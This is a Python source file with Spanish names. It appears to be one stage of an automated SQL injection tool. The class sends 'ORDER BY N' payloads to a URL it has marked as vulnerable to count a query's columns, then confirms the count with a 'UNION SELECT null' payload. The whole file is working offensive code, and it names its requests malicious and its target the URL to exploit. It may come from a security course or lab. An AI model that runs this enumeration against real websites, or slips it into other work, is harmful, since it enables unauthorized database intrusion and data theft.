from Interfaces.EstrategiaDeEnrutamiento import EstrategiaDeEnrutamiento
from Services.Peticiones import Peticiones

from urllib.error import HTTPError

class EstrategiaEnumeracionColumnas(EstrategiaDeEnrutamiento):
    def __init__(self,servicio_peticiones:Peticiones):
        self.__peticiones = servicio_peticiones
        super().__init__()
        self.__null=["null"]
    def __enumerarcolumnas(self):
        try:
            vulnerables = self._datos.categorias_web_vulnerables
            primera_categoria = next(iter(vulnerables.values()))
            self._datos.agregar_url_explotar(primera_categoria["Url"])
            print(f"3.-Ruta a explotar {self._datos.url_explotar}")

            while self._datos.inicio > 0 :
                determinar_existencia_columnas = f"Order by {self._datos.inicio} -- -"
                url_con_payload = self._datos.url_explotar+determinar_existencia_columnas
                peticion_maliciosa = self.__peticiones.enviarpeticion(url_con_payload)
                if peticion_maliciosa.status_code == 200:
                    
                    self._datos.aumentar_columnas_detectadas()
                    self._datos.disminuir_inicio()
                else:
                    self._datos.disminuir_inicio()
            print(f"Primera enumeracion de columnas:{self._datos.columnasdetectadas}")
        except HTTPError as e:
            print(f"Ocurrio un error al realizar la enumeracion de columnas {e}")
    def __confirmarnumerodecolumnasencontrado(self):
        try:
            numero_null = ", ".join(self.__null*self._datos.columnasdetectadas)
            payload_confirmacion_columnas =f"union select {numero_null} from dual -- -"
            url_completa_de_confirmacion = self._datos.url_explotar+payload_confirmacion_columnas
            respuesta_get = self.__peticiones.enviarpeticion(url_completa_de_confirmacion)
            if respuesta_get.status_code == 200:
                print(f"4.-Confirmado tiene {self._datos.columnasdetectadas} columnas")
            else :
                print(f"No se pudo confirmar el numero de columnas sea igual a  {self._datos.columnasdetectadas}")

            
        except HTTPError as e:
            print(f"Ocurrio un error al confirmar el numero de columnas \n {e}")
    def correr(self):
        self.__enumerarcolumnas()
        self.__confirmarnumerodecolumnasencontrado()
        


        